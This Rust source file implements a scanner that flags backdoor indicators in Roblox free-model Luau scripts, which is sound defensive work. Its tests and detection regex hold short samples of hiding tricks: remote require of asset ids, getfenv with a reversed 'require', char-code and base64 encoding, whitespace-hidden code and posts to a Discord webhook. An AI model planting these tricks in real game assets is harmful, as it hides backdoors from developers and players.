//! `rbx sg --backdoors`: what free models use to bring in, hide and send out
//! more than they show.
use std::collections::BTreeMap;
use std::ops::Range;
use std::path::Path;
use std::sync::LazyLock;

use full_moon::LuaVersion;
use full_moon::ast::{self, BinOp, Expression, Suffix};
use full_moon::tokenizer::{Lexer, LexerResult, Symbol, Token, TokenType};
use rayon::prelude::*;
use regex::Regex;
use serde_json::{Value, json};

use super::Failure;
use super::luau_constants::{Constant, Constants, spelled};
use super::luau_names::{Call, Names, with_names};
use super::luau_types::scripts_of;
use super::tools::{Scopes, ScriptMapping, copies_mark};
use crate::cli::ScriptGrepArgs;

/// Names that run or fetch code, which few games write to hide them.
const REACHING: [&str; 4] = ["require", "loadstring", "getfenv", "setfenv"];
/// So many spaces push code out of sight, on a line that has some already and
/// at the start of one.
const FAR: [usize; 2] = [60, 200];
/// Fewer letters given by their codes hide nothing.
const CODES: usize = 5;
/// A smaller number is the index of something and not an id of Roblox.
const LEAST_ID: f64 = 10_000.0;
/// The locals followed from one to the next to what a value is.
const NAMES: usize = 6;
/// The ids named of one script.
const LISTED_IDS: usize = 8;

fn pattern(text: &str) -> Regex {
    Regex::new(text).expect("a pattern of this file")
}

/// Whether a text names what runs code, fetches it or talks to others.
fn is_telling(text: &str) -> bool {
    static TELLING: LazyLock<Regex> = LazyLock::new(|| {
        pattern(
            r"(?i)require|loadstring|[gs]etfenv|https?://|HttpService|InsertService|MarketplaceService|PostAsync|GetObjects|LoadAsset",
        )
    });
    TELLING.is_match(text)
}

fn is_plain(text: &str) -> bool {
    let mut letters = text.chars();
    text.len() > 3 && letters.all(|letter| letter == ' ' || letter.is_ascii_graphic())
}

fn quoted(text: &str) -> String {
    let start = text.chars().take(80).collect::<String>();
    let more = if start.len() < text.len() {
        "\u{2026}"
    } else {
        ""
    };
    format!("\"{start}{more}\"")
}

fn decoded(text: &str) -> Option<String> {
    let bytes = base64::decode(text).ok().filter(|_| text.len() >= 12)?;
    let text = String::from_utf8(bytes).ok()?;
    is_telling(&text).then_some(text)
}

/// What one script does that few games do.
#[derive(Default)]
struct Found {
    /// By line, the byte each begins at and the words for it.
    marks: BTreeMap<usize, Vec<(usize, String)>>,
    /// The ids it sells and those of the places it sends players to.
    sells: Vec<f64>,
    sends: Vec<f64>,
}

struct Search<'a> {
    source: &'a str,
    names: &'a Names,
    constants: Constants<'a>,
    tokens: Vec<Token>,
    found: Found,
}

/// `None` where the script does not parse.
fn search(source: &str) -> Option<Found> {
    with_names(source, |names| {
        let read = Lexer::new(source, LuaVersion::luau()).collect();
        let (LexerResult::Ok(tokens) | LexerResult::Recovered(tokens, _)) = read else {
            return None;
        };
        let mut search = Search {
            source,
            names: &names,
            constants: Constants::new(source, &names, true),
            tokens,
            found: Found::default(),
        };
        search.hidden();
        search.reached();
        for call in &names.calls {
            search.called(call);
        }
        Some(search.found)
    })
    .flatten()
}

impl Search<'_> {
    fn tell(&mut self, at: usize, words: String) {
        let before = &self.source[..at];
        let start = before.rfind('\n').map_or(0, |end| end + 1);
        let line = before.matches('\n').count() + 1;
        let marks = self.found.marks.entry(line).or_default();
        marks.push((at - start, words));
    }

    /// Code far to the right and words that are not written as they read.
    fn hidden(&mut self) {
        let mut told = Vec::new();
        let is_reversed = self.source.contains("reverse");
        let mut codes = (0, String::new());
        for (index, token) in self.tokens.iter().enumerate() {
            let at = token.start_position().bytes();
            match token.token_type() {
                TokenType::Whitespace { characters } if !characters.contains('\n') => {
                    let starts = at == 0 || self.source[..at].ends_with('\n');
                    let next = self.tokens.get(index + 1).filter(|next| {
                        !next.token_type().is_trivia() && *next.token_type() != TokenType::Eof
                    });
                    if let Some(next) = next
                        && characters.len() >= FAR[usize::from(starts)]
                    {
                        let words = "code pushed out of sight".to_string();
                        told.push((next.start_position().bytes(), words));
                    }
                    continue;
                }
                TokenType::Number { .. } => {
                    if codes.1.is_empty() {
                        codes.0 = at;
                    }
                    let code = token.to_string().parse::<u8>().unwrap_or(0);
                    codes.1.push(char::from(code));
                    continue;
                }
                TokenType::Symbol {
                    symbol: Symbol::Comma,
                } => continue,
                kind if kind.is_trivia() => continue,
                _ => {}
            }
            let (from, letters) = std::mem::take(&mut codes);
            if letters.len() >= CODES && is_telling(&letters) {
                told.push((from, format!("codes for {}", quoted(&letters))));
            }
            let Some((text, codes)) = spelled(token) else {
                continue;
            };
            let backwards = text.chars().rev().collect::<String>();
            if codes >= CODES && is_plain(&text) {
                told.push((at, format!("codes for {}", quoted(&text))));
            } else if let Some(text) = decoded(&text) {
                told.push((at, format!("base64 for {}", quoted(&text))));
            } else if is_reversed && is_telling(&backwards) {
                told.push((at, format!("{} backwards", quoted(&backwards))));
            }
        }
        for (at, words) in told {
            self.tell(at, words);
        }
    }

    /// The function of Roblox a name stands for, also where a local was given
    /// it.
    fn meant(&self, name: &str, definition: Option<usize>) -> Option<&'static str> {
        let name = match definition {
            Some(definition) => {
                let value = self.names.definitions[definition].value.clone()?;
                self.source[value].trim()
            }
            None => name,
        };
        REACHING.into_iter().find(|reaching| *reaching == name)
    }

    fn reached(&mut self) {
        let names = self.names;
        for (index, used) in names.uses.iter().enumerate() {
            let Some(meant) = self.meant(&used.name, used.definition) else {
                continue;
            };
            let bytes = used.start..used.start + used.name.len();
            let words = match meant {
                _ if meant != "require" && used.definition.is_some() => continue,
                "loadstring" => Some("runs text as code".to_string()),
                "getfenv" | "setfenv" => Some("reaches functions by a text".to_string()),
                _ => {
                    let mut locals = names.definitions.iter();
                    if locals.any(|local| local.value.as_ref() == Some(&bytes)) {
                        continue;
                    }
                    let given = names.calls.iter().find_map(|call| {
                        let callee = self.source[call.callee.clone()].trim_end();
                        if call.root == Some(index) && callee == used.name {
                            return Some(call.arguments.first());
                        }
                        let at = call.arguments.iter().position(|given| *given == bytes)?;
                        call.arguments[at + 1..].last().map(Some)
                    });
                    match given {
                        Some(given) => given.and_then(|given| self.run(given)),
                        None => Some("require under another name".to_string()),
                    }
                }
            };
            if let Some(words) = words {
                self.tell(used.start, words);
            }
        }
    }

    /// What `require` runs, unless it is a module of the game.
    fn run(&self, given: &Range<usize>) -> Option<String> {
        let id = match self.constants.at(given) {
            Some(Constant::Number(id)) => Some(id),
            Some(Constant::Text(_)) => return None,
            None => self.passed(given),
        };
        if let Some(id) = id {
            return Some(format!("runs asset {id} of the Creator Store"));
        }
        let is_id = self.is_looked_up_at(given, NAMES);
        is_id.then(|| "runs what a value names".to_string())
    }

    /// The id a function that passes its parameter on is called with.
    fn passed(&self, given: &Range<usize>) -> Option<f64> {
        let names = self.names;
        let used = names.uses.iter().find(|used| used.start == given.start)?;
        let definition = used
            .definition
            .filter(|_| self.source[given.clone()] == used.name)?;
        let function = names.definitions[definition].function?;
        let before = names.definitions[..definition].iter();
        let before = before.filter(|other| other.function == Some(function));
        let place = before.filter(|other| other.name != "self").count();
        let name = names.functions[function].name.as_deref()?;
        let mut calls = names.calls.iter().filter(|call| {
            let callee = self.source[call.callee.clone()].trim_end();
            callee.replace(':', ".") == name
        });
        calls.find_map(|call| {
            let id = self.constants.at(call.arguments.get(place)?)?.number()?;
            (id >= LEAST_ID).then_some(id)
        })
    }

    fn is_looked_up_at(&self, place: &Range<usize>, names: usize) -> bool {
        let value = |read: &Expression, from| self.is_looked_up(read, from, names).then_some(());
        self.constants.with(place, value).is_some()
    }

    /// Whether an expression is a number or a text looked up or put together,
    /// and not the way to a module, also by so many `names` for it.
    fn is_looked_up(&self, read: &Expression, from: usize, names: usize) -> bool {
        let inner = |read: &Expression| self.is_looked_up(read, from, names);
        match read {
            Expression::Number(_) => true,
            Expression::Parentheses { expression, .. }
            | Expression::TypeAssertion { expression, .. } => inner(expression),
            Expression::BinaryOperator { lhs, binop, rhs } => match binop {
                BinOp::And(_) | BinOp::Or(_) => inner(lhs) || inner(rhs),
                _ => true,
            },
            Expression::Var(ast::Var::Name(_)) => {
                let meant = |start: usize| {
                    let used = self.names.uses.iter().find(|used| used.start == start)?;
                    used.definition
                };
                let Some(local) = meant(self.constants.place(read, from)).filter(|_| names > 0)
                else {
                    return false;
                };
                let first = self.names.definitions[local].value.iter();
                let later = self.names.given.iter();
                let later = later.filter(|set| meant(set.target.start) == Some(local));
                let mut given = first.chain(later.map(|set| &set.value));
                given.any(|given| self.is_looked_up_at(given, names - 1))
            }
            Expression::Var(ast::Var::Expression(field)) => match field.suffixes().last() {
                Some(Suffix::Index(ast::Index::Dot { name, .. })) => {
                    name.token().to_string() == "Value"
                }
                _ => false,
            },
            Expression::FunctionCall(call) => match call.suffixes().last() {
                Some(Suffix::Call(ast::Call::MethodCall(method))) => {
                    method.name().token().to_string() == "GetAttribute"
                }
                Some(Suffix::Call(_)) => call.prefix().to_string().trim() == "tonumber",
                _ => false,
            },
            _ => false,
        }
    }

    fn called(&mut self, call: &Call) {
        let callee = self.source[call.callee.clone()].trim_end();
        let (on, method) = callee.rsplit_once([':', '.']).unwrap_or(("", callee));
        let method = method.trim_start();
        let words = match method {
            "char" | "concat" => {
                let Some(Constant::Text(text)) = self.constants.at(&call.bytes) else {
                    return;
                };
                let (words, is_told) = match method {
                    "char" => ("codes for", is_plain(&text) || is_telling(&text)),
                    _ => ("puts together", is_telling(&text)),
                };
                is_told.then(|| format!("{words} {}", quoted(&text)))
            }
            "PostAsync" | "RequestAsync" | "GetAsync" => self.talks(call, on, method),
            "LoadAsset" | "LoadAssetVersion" | "GetObjects" => {
                let is_own = !self.is_service(call, on, &["InsertService", "game", "Game"]);
                match call.arguments.first().and_then(|id| self.constants.at(id)) {
                    Some(Constant::Number(id)) => Some(format!("inserts asset {id}")),
                    _ if is_own => None,
                    Some(Constant::Text(id)) => Some(format!("inserts {}", quoted(&id))),
                    None => Some("inserts an asset that a value names".to_string()),
                }
            }
            _ if method.starts_with("Prompt") && method.contains("Purchase") => {
                self.found.sells.extend(self.id(call, 1));
                None
            }
            _ if method.starts_with("Teleport") => {
                self.found.sends.extend(self.id(call, 0));
                None
            }
            _ => None,
        };
        if let Some(words) = words {
            self.tell(call.bytes.start, words);
        }
    }

    fn id(&self, call: &Call, place: usize) -> Option<f64> {
        match self.constants.at(call.arguments.get(place)?)? {
            Constant::Number(id) => (id >= LEAST_ID).then_some(id),
            Constant::Text(_) => None,
        }
    }

    /// Whether a method is called on one of these services, by its name or
    /// that of a local that holds it.
    fn is_service(&self, call: &Call, on: &str, services: &[&str]) -> bool {
        let value = self.constants.given(call.callee.start);
        let on = match value.filter(|_| !on.contains(['.', ':', '('])) {
            Some(value) => &self.source[value],
            None => on,
        };
        let named = |service: &&str| on == *service || service.len() > 4 && on.contains(service);
        services.iter().any(named)
    }

    fn talks(&self, call: &Call, on: &str, method: &str) -> Option<String> {
        static HOST: LazyLock<Regex> = LazyLock::new(|| pattern(r"https?://([\w.-]+)"));
        let mut waiting = call.arguments.iter().rev().cloned().collect::<Vec<_>>();
        let mut seen = 0;
        while let Some(given) = waiting.pop() {
            // The pieces of an address one after the other are the address.
            let within = self.tokens.iter().filter(|token| {
                let at = token.start_position().bytes();
                given.contains(&at)
            });
            let texts = within.filter_map(|token| match token.token_type() {
                TokenType::InterpolatedString { literal, .. } => Some(literal.to_string()),
                _ => spelled(token).map(|(text, _)| text),
            });
            let whole = self.constants.at(&given).map(Constant::text);
            let text = whole.unwrap_or_else(|| texts.collect::<String>());
            if let Some(host) = HOST.captures(&text) {
                return Some(format!("talks to {}", &host[1]));
            }
            seen += 1;
            let uses = self.names.uses.iter();
            let uses = uses.filter(|used| seen < 40 && given.contains(&used.start));
            waiting.extend(uses.filter_map(|used| self.constants.given(used.start)));
        }
        let is_service = self.is_service(call, on, &["HttpService"]);
        let is_only_of_http = method != "GetAsync" && on.to_lowercase().contains("http");
        let words = "talks to an address the script does not show";
        (is_service || is_only_of_http).then(|| words.to_string())
    }
}

/// `sells 12345678, 23456789; sends players to place 34567890`.
fn of_ids(found: &Found) -> Option<String> {
    let listed = |words: &str, ids: &[f64]| {
        let mut ids = ids.to_vec();
        ids.sort_by(f64::total_cmp);
        ids.dedup();
        let left = ids.len().saturating_sub(LISTED_IDS);
        let named = ids.iter().take(LISTED_IDS).map(f64::to_string);
        let more = (left > 0).then(|| format!("{left} more"));
        let named = named.chain(more).collect::<Vec<_>>().join(", ");
        (!named.is_empty()).then(|| format!("{words} {named}"))
    };
    let told = [
        listed("sells", &found.sells),
        listed("sends players to place", &found.sends),
    ];
    let told = told.into_iter().flatten().collect::<Vec<_>>();
    (!told.is_empty()).then(|| told.join("; "))
}

pub(super) fn backdoors(
    root: &Path,
    source: &Path,
    args: &ScriptGrepArgs,
) -> Result<Value, Failure> {
    let mapping = ScriptMapping::new(root, source);
    let scope = args.scope.iter().chain(&args.paths).cloned();
    let scope = Scopes::named(&mapping, &scope.collect::<Vec<_>>())?;
    let mut by_text = BTreeMap::<String, Vec<String>>::new();
    let scripts = mapping.texts(|path| scope.holds(path))?;
    let count = scripts.len();
    for (path, text) in scripts {
        by_text.entry(text).or_default().push(path);
    }
    let read = by_text.par_iter();
    let read = read.map(|(text, paths)| (text, paths, search(text)));
    let read = read.collect::<Vec<_>>();
    let (mut results, mut ids, mut unread) = (BTreeMap::new(), BTreeMap::new(), Vec::new());
    for (text, paths, found) in read {
        let Some(found) = found else {
            unread.extend(paths.iter().map(String::as_str));
            continue;
        };
        if let Some(told) = of_ids(&found) {
            ids.insert(&paths[0], json!({ "path": paths[0], "mark": told }));
        }
        if found.marks.is_empty() {
            continue;
        }
        let lines = text.lines().collect::<Vec<_>>();
        let hits = found.marks.into_iter().map(|(line, mut marks)| {
            marks.sort();
            let at = marks.last().map_or(0, |(at, _)| *at);
            let words = marks.into_iter().map(|(_, words)| words);
            let mut words = words.collect::<Vec<_>>();
            words.dedup();
            json!({ "line": line, "text": lines[line - 1], "at": at, "mark": words.join(", ") })
        });
        let mut result = json!({ "path": paths[0], "hits": hits.collect::<Vec<_>>() });
        let copies = paths[1..].iter().map(String::as_str).collect::<Vec<_>>();
        if let Some(mark) = copies_mark(&paths[0], &copies) {
            result["mark"] = json!(mark);
            result["copies"] = json!(copies);
        }
        results.insert(&paths[0], result);
    }
    let mut notes = scope.unknown;
    if results.is_empty() {
        notes.push(format!(
            "no indicators in {}",
            scripts_of(count - unread.len())
        ));
    }
    if !unread.is_empty() {
        unread.sort_unstable();
        notes.push(format!(
            "not searched, for they do not parse: {}",
            unread.join(", ")
        ));
    }
    let mut result = json!({ "results": results.into_values().collect::<Vec<_>>() });
    if !ids.is_empty() {
        result["ids"] = json!(ids.into_values().collect::<Vec<_>>());
    }
    if !notes.is_empty() {
        result["note"] = json!(notes.join("\n"));
    }
    Ok(result)
}

#[cfg(test)]
mod tests {
    use super::{of_ids, search};

    #[test]
    fn what_free_models_bring_in_and_hide_is_named_and_what_games_do_is_not() {
        let gap = " ".repeat(300);
        for (source, told) in [
            (
                "require(4867299721).load()",
                "runs asset 4867299721 of the Creator Store",
            ),
            (
                "local id = 0x1F\nrequire(id)",
                "runs asset 31 of the Creator Store",
            ),
            (
                "local a, b = 48672, 99721\nlocal id = a * 1e5 + b\nrequire(tonumber(\"48672\" .. b))\nrequire(id)",
                "runs asset 4867299721 of the Creator Store; runs asset 4867299721 of the Creator Store",
            ),
            (
                "local function load(id)\n\treturn require(id)\nend\nload(4867299721)",
                "runs asset 4867299721 of the Creator Store",
            ),
            ("require(script.Id.Value)", "runs what a value names"),
            (
                "local id = script:GetAttribute(\"Id\")\nrequire(id)",
                "runs what a value names",
            ),
            (
                "local r = require\nr(12345)",
                "runs asset 12345 of the Creator Store",
            ),
            (
                "local id = 0\nfor _, d in { 4, 8 } do id = id * 10 + d end\nrequire(id)",
                "runs what a value names",
            ),
            ("Lib.run = require", "require under another name"),
            (
                "local s = table.concat({ \"load\", \"string\" })",
                "puts together \"loadstring\"",
            ),
            (
                "pcall(require, script.Shop) pcall(require, 12345)",
                "runs asset 12345 of the Creator Store",
            ),
            (
                "local Shop = require(script.Shop)\nlocal function require() end",
                "",
            ),
            (
                "for _, m in script:GetChildren() do require(m) end require(\"@Lib\") require(script[name])",
                "",
            ),
            ("local ls = loadstring -- run", "runs text as code"),
            (
                "-- getfenv()\n--[[\nrequire(4867299721)\nloadstring(x)()\n]]\nprint(\"require(4867299721)\", [[loadstring()]])",
                "",
            ),
            (
                "getfenv()[string.reverse(\"eriuqer\")](1)",
                "reaches functions by a text, \"require\" backwards",
            ),
            (
                "local s = \"\\114\\101\\113\\117\\105\\114\\101\"",
                "codes for \"require\"",
            ),
            (
                "local s = { 114, 101, 113, 117, 105, 114, 101 }\nlocal t = string.char(108, 111, 97, 100)\nlocal size = { 1, 2, 3, 4, 5, 6 }",
                "codes for \"require\"; codes for \"load\"",
            ),
            (
                "local s = \"aHR0cHM6Ly9leGFtcGxlLmNvbS94\"\nlocal key = \"QWxhZGRpbjpvcGVuc2VzYW1l\"",
                "base64 for \"https://example.com/x\"",
            ),
            (
                &format!("print(1){gap}print(2)\n{gap}print(3)"),
                "code pushed out of sight; code pushed out of sight",
            ),
            (&format!("print(1){gap}-- print(2)\n\t\t\tprint(3)"), ""),
            (
                "Http:PostAsync(\n\t\"https://discord.com/api/webhooks/1\",\n\tbody\n)",
                "talks to discord.com",
            ),
            (
                "local h = game:GetService(\"HttpService\")\nlocal url = \"https://\" .. \"example.com/\" .. id\nh:RequestAsync({ Url = url, Method = \"POST\" })\nh:GetAsync(script.Url.Value)\nstore:GetAsync(key)",
                "talks to example.com; talks to an address the script does not show",
            ),
            ("-- Http:PostAsync(\"https://discord.com/\")", ""),
            (
                "game:GetService(\"InsertService\"):LoadAsset(4867299721)",
                "inserts asset 4867299721",
            ),
            (
                "Market:PromptProductPurchase(player, 918273645)\nMarket:PromptGamePassPurchase(player, Passes.Vip)\nTeleport:Teleport(606849621, p)",
                "sells 918273645; sends players to place 606849621",
            ),
        ] {
            let mut found = search(source).unwrap();
            let marks = std::mem::take(&mut found.marks)
                .into_values()
                .map(|mut marks| {
                    marks.sort();
                    let words = marks.into_iter().map(|(_, words)| words);
                    words.collect::<Vec<_>>().join(", ")
                });
            let told_of = marks.chain(of_ids(&found)).collect::<Vec<_>>();
            assert_eq!(told_of.join("; "), told, "{source}");
        }
        assert!(search("local = 1").is_none());
    }
}
